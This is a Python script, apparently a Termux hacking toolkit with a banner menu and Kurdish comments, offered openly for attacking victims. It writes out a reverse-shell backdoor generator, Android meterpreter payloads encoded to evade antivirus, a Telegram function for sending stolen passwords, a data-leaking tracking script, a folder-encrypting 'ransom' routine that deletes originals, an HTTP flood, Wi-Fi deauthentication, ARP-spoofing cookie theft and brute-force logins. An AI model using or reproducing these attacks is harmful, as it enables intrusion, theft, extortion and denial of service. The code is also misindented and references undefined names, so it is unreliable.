import os, sys, socket, threading, time, requests, urllib.request

# --- Colors & Design ---
R, G, Y, C, W = '\033[91m', '\033[92m', '\033[93m', '\033[96m', '\033[0m'

def banner():
    os.system("clear")
    print(f"""
    {C}███╗   ███╗ █████╗ ████████╗███████╗███╗   ██╗
    ████╗ ████║██╔══██╗╚══██╔══╝██╔════╝████╗  ██║
    ██╔████╔██║███████║   ██║   █████╗  ██╔██╗ ██║
    ██║╚██╔╝██║██╔══██║   ██║   ██╔════╝██║╚██╗██║
    ██║ ╚═╝ ██║██║  ██║   ██║   ███████╗██║ ╚████║
    ╚═╝     ╚═╝╚═╝  ╚═╝   ╚═╝   ╚══════╝╚═╝  ╚═══╝{W}
    {R}      [ MATEN ULTIMATE FRAMEWORK - V3.5 ]{W}
    
    """)
    
    def deep_menu():
    print(f"""
    {R}───[ 01. Web Penetration Frameworks  ]───{W} (SQLmap, XSStrike, WPScan)
    {G}───[ 02. Network Exploitation        ]───{W} (Bettercap, Ettercap, MITMProxy)
    {Y}───[ 03. Social Engineering Hub     ]───{W} (Seeker, PyPhisher, NexPhisher)
    {C}───[ 04. Mobile Hacking Arsenal     ]───{W} (Metasploit, PhoneSploit, Ghost)
    {R}───[ 05. Wireless Domination        ]───{W} (Aircrack-ng, Wifite, Fluxion)
    {G}───[ 06. OSINT & Reconnaissance     ]───{W} (Sherlock, Photon, FinalRecon)
    {Y}───[ 07. Stress & DDoS Clusters     ]───{W} (MHDDoS, Slowloris, UFONet)
    """)
    
    def send_to_telegram(message):
    # لێرەدا تۆکن و چات ئایدی بۆتەکەت دادەنێیت
    token = "YOUR_BOT_TOKEN"
    chat_id = "YOUR_CHAT_ID"
    url = f"https://api.telegram.org/bot{token}/sendMessage?chat_id={chat_id}&text={message}"
    try:
        requests.get(url)
    except:
        pass

# نموونەی بەکارهێنان لە ناو مۆدیوڵەکانی تر:
# ئەگەر پاسوۆردێک دۆزرایەوە، بانگی ئەم فەنکشنە بکە:
# send_to_telegram(f"Target Hacked! Password: {password}")

def deep_menu():
    print(f"""
    {R}───[ 01. Web Penetration Frameworks  ]───{W} (SQLmap, XSStrike, WPScan)
    {G}───[ 02. Network Exploitation        ]───{W} (Bettercap, Ettercap, MITMProxy)
    {Y}───[ 03. Social Engineering Hub     ]───{W} (Seeker, PyPhisher, NexPhisher)
    {C}───[ 04. Mobile Hacking Arsenal     ]───{W} (Metasploit, PhoneSploit, Ghost)
    {R}───[ 05. Wireless Domination        ]───{W} (Aircrack-ng, Wifite, Fluxion)
    {G}───[ 06. OSINT & Reconnaissance     ]───{W} (Sherlock, Photon, FinalRecon)
    {Y}───[ 07. Stress & DDoS Clusters     ]───{W} (MHDDoS, Slowloris, UFONet)
    """)


    # --- 1. AUTO EXPLOIT (Nmap Engine) ---
    if cmd == "01":
        target = input(f"{G}[?] Target IP: {W}")
        print(f"{Y}[*] Hunting for exploits on {target}...{W}")
        os.system(f"nmap --script exploit -Pn {target}")

    # --- 2. CAM HACK (Phishing Setup) ---
    elif cmd == "02":
        print(f"{R}[!] Starting Camera Phishing Server...{W}")
        # ئەمە پێویستی بە تووڵێکی وەک PyPhisher یان Seekers هەیە
        if not os.path.isdir("Seeker"):
            os.system("git clone https://github.com/thewhiteh4t/seeker.git")
        os.system("cd seeker && python3 seeker.py")

    elif cmd == "--grab":
        banner()
        target_url = input(f"{Y}[?] Enter your Phishing URL to inject: {W}")
        print(f"{C}[*] Injecting Tracking Script...{W}")
        # ئەم سکریپتە زانیاری مۆبایلەکەی بۆت دەنێرێتەوە
        js_code = "<script>fetch('https://your-api.com/log?data=' + navigator.userAgent);</script>"
        print(f"{G}[+] Script Ready! Add this to your index.html{W}")
        

    elif cmd == "--hunter":
        banner()
        target = input(f"{Y}[?] Target Local IP: {W}")
        print(f"{C}[*] Probing for Zero-Day vulnerabilities...{W}")
        # بەکارهێنانی ئێنماپ بە شێوەیەکی زیرەک بۆ دۆزینەوەی کێشەی سێرڤەرەکان
        os.system(f"nmap -sV --script=vuln {target}")
        

    # --- 3. WIFI JAMMER ---
    elif cmd == "03":
        iface = input(f"{Y}[?] Interface (wlan0mon): {W}")
        print(f"{R}[!!!] JAMMING ALL SIGNALS...{W}")
        os.system(f"sudo aireplay-ng --deauth 0 -a [BSSID] {iface}")

    elif cmd == "--cam-gps":
        print("[!] Starting Seeker (GPS & Cam Grabber)...")
        if not os.path.isdir("seeker"):
            os.system("git clone https://github.com/thewhiteh4t/seeker.git")
        os.system("cd seeker && python3 seeker.py -t manual")

    elif cmd == "--ransom":
        folder = input("Folder Path to Lock: ")
        password = input("Encryption Key: ")
        print(f"[*] Locking {folder}...")
        # بەکارهێنانی gpg بۆ قوفڵکردن
        os.system(f"find {folder} -type f -exec gpg --batch --yes --passphrase '{password}' -c {{}} \;")
        os.system(f"find {folder} -type f ! -name '*.gpg' -delete")
        print("[+] Files Encrypted and Originals Deleted.")


    elif cmd == "--payload":
        ip = input("LHOST (Your IP): ")
        port = input("LPORT: ")
        name = input("Output Name (e.g. hack.apk): ")
        print("[*] Building Backdoor...")
        os.system(f"msfvenom -p android/meterpreter/reverse_tcp LHOST={ip} LPORT={port} -o {name}")
        print(f"[+] Payload saved as {name}")


    elif cmd == "--hunter":
        target = input("Target IP/Domain: ")
        print("[*] Hunting for Zero-Day Vulnerabilities...")
        os.system(f"nmap -sV --script=vuln,exploit {target}")
        
    elif cmd == "--nuclear":
        target = input("Target URL (e.g. http://victim.com): ")
        print("[!!!] Launching Nuclear HTTP Flood...")
        # بەکارهێنانی فەرمانی 'ab' (Apache Benchmark) بۆ هێرشی خێرا
        os.system(f"ab -n 100000 -c 1000 {target}/")
        
    elif cmd == "--sniff-all":
        iface = input("Interface (wlan0): ")
        print("[*] Poisoning Network & Sniffing Passwords...")
        os.system(f"sudo bettercap -iface {iface} -eval 'net.probe on; set http.proxy.sslstrip true; http.proxy on; net.sniff on'")
        
        
            elif cmd == "--screen":
        session_id = input("Meterpreter Session ID: ")
        print("[*] Grabbing Victim Screen...")
        os.system(f"msfconsole -x 'sessions -i {session_id}; screengrab; exit'")
        
    elif cmd == "--kill-wifi":
        bssid = input("Target Router BSSID: ")
        iface = input("Monitor Mode Interface: ")
        print(f"[!] Killing connection for all devices on {bssid}...")
        os.system(f"sudo aireplay-ng --deauth 0 -a {bssid} {iface}")
 
    elif cmd == "--exploit":
        ip = input("Target IP: ")
        print("[*] Searching for direct entry points...")
        os.system(f"nmap -sV --script=exploit -Pn {ip}")
       
    elif cmd == "--brute-force":
        target = input("[?] Target IP: ")
        user = input("[?] Username to target: ")
        wordlist = "/data/data/com.termux/files/home/passwords.txt"
        print(f"{R}[!] Starting Multi-Threaded Attack...{W}")
        # بەکارهێنانی Hydra کە یەکێکە لە بەهێزترینەکان
        os.system(f"hydra -l {user} -P {wordlist} {target} ssh -t 4")
 

    elif cmd == "--sql-hunt":
        url = input("[?] Site URL (with id=): ")
        print(f"{G}[*] Dumping Database Tables...{W}")
        os.system(f"sqlmap -u '{url}' --batch --dbs --random-agent")

     elif cmd == "--fud-payload":
        lhost = input("[?] Your IP (LHOST): ")
        lport = input("[?] Your Port (LPORT): ")
        print(f"{Y}[*] Encoding Payload to Bypass Antivirus...{W}")
        os.system(f"msfvenom -p android/meterpreter/reverse_tcp LHOST={lhost} LPORT={lport} R | pyame -e x86/shikata_ga_nai -i 10 > system_update.py")

     elif cmd == "--ghost":
        print(f"{C}[*] Routing all traffic through Tor Network...{W}")
        os.system("tor & sleep 5 && proxychains4 python3 esh.py")

    elif cmd == "--auto-pwn":
        target = input("[?] Target IP/URL: ")
        print(f"{R}[!] Deep Analysis & Auto-Exploiting...{W}")
        # ئەم فەرمانە بەدوای هەموو کونی هاکەکاندا دەگەڕێت و هەوڵی چوونە ناوەوە دەدات
        os.system(f"nmap --script=vuln,exploit,auth,default -Pn {target}")
        

         elif cmd == "--anon-shield":
        print(f"{C}[*] Rotating IP through 10 Global Proxies...{W}")
        os.system("sudo tor-ghost start && proxychains4 curl ifconfig.me")

       elif cmd == "--fb-brute":
        print(f"{Y}[*] Injecting Multi-Threaded Brute-Force Module...{W}")
        # ئەمە نموونەی فەرمانێکی زۆر بەهێزە کە پێویستی بە وۆردلیستێکی گەورە هەیە
        os.system(f"python3 lib/facebook_brute.py -u {user} -w {wordlist} --proxy proxies.txt")
        
    elif cmd == "--signal-jam":
        print(f"{R}[!!!] WARNING: Disrupted Radio Signals in 50m Range...{W}")
        os.system("sudo airmon-ng start wlan0 && sudo hcidump -i hci0 --raw")
        
    elif cmd == "--metasploit":
        print(f"{R}[!] Launching Metasploit Framework Integration...{W}")
        os.system("msfconsole")

    elif cmd == "--setoolkit":
        print(f"{Y}[*] Opening Social-Engineer Toolkit...{W}")
        os.system("git clone https://github.com/trustedsec/social-engineer-toolkit.git setoolkit && cd setoolkit && python3 setup.py install")

    elif cmd == "--routersploit":
        print(f"{C}[*] Starting Embedded Device Exploitation...{W}")
        os.system("python3 -m rsf")

    elif cmd == "--phonesploit":
        os.system("git clone https://github.com/Zucccs/PhoneSploit && cd PhoneSploit && python3 main_linux.py")

        

    elif cmd == "--hijack":
        target = input("Victim IP: ")
        # دروستکردنی فایلی فەرمان بۆ بێتەرکاپ
        with open("stealer.cap", "w") as f:
            f.write(f"net.probe on\nset arp.spoof.targets {target}\narp.spoof on\nset net.sniff.local true\nnet.sniff on\n")
        print("[*] Sniffing Cookies and Sessions...")
        os.system(f"sudo bettercap -caplet stealer.cap")
        

    # --- 4. PAYLOAD GENERATOR (Encrypted) ---
    elif cmd == "04":
        ip = input(f"{G}[?] Your IP (LHOST): {W}")
        port = input(f"{G}[?] Your Port (LPORT): {W}")
        out = input(f"{G}[?] Output Name: {W}")
        with open(out, "w") as f:
            f.write(f"import socket,os,pty;s=socket.socket();s.connect(('{ip}',{port}));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn('/bin/bash')")
        print(f"{G}[+] Backdoor ready: {out}{W}")

    # --- 5. HIJACKER ---
    elif cmd == "05":
        victim = input(f"{Y}[?] Victim IP: {W}")
        os.system(f"sudo bettercap -eval 'net.probe on; arp.spoof on; set arp.spoof.targets {victim}; net.sniff on'")

    # --- 6. NUCLEAR FLOOD ---
    elif cmd == "06":
        target = input(f"{R}[?] Target IP/URL: {W}")
        def flood():
            while True:
                try:
                    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    s.connect((target.split("//")[-1].split("/")[0], 80))
                    s.send(b"GET / HTTP/1.1\r\n\r\n")
                except: pass
        for _ in range(1000): threading.Thread(target=flood).start()
        print(f"{G}[+] Attack launched with 1000 threads!{W}")

    # --- 7. SETUP ---
    elif cmd == "07":
        print(f"{Y}[*] Adding Repositories & Installing Weapons...{W}")
        os.system("pkg install x11-repo root-repo unstable-repo -y")
        os.system("pkg update -y")
        
        # دابەزاندنی ئەو تووڵانەی کە لە pkg نین بە شێوەی ئۆتۆماتیکی
        tools = {
            "sqlmap": "https://github.com/sqlmapproject/sqlmap",
            "Zphisher": "https://github.com/htr-tech/zphisher",
            "Sherlock": "https://github.com/sherlock-project/sherlock"
        }
        
        for name, link in tools.items():
            print(f"{G}[+] Downloading {name}...{W}")
            os.system(f"git clone {link}")
            
        print(f"{G}[+] System is now a Nuclear Weapon.{W}")


if __name__ == "__main__":
    try: main()
    except KeyboardInterrupt: print(f"\n{R}[!] Aborted.{W}")

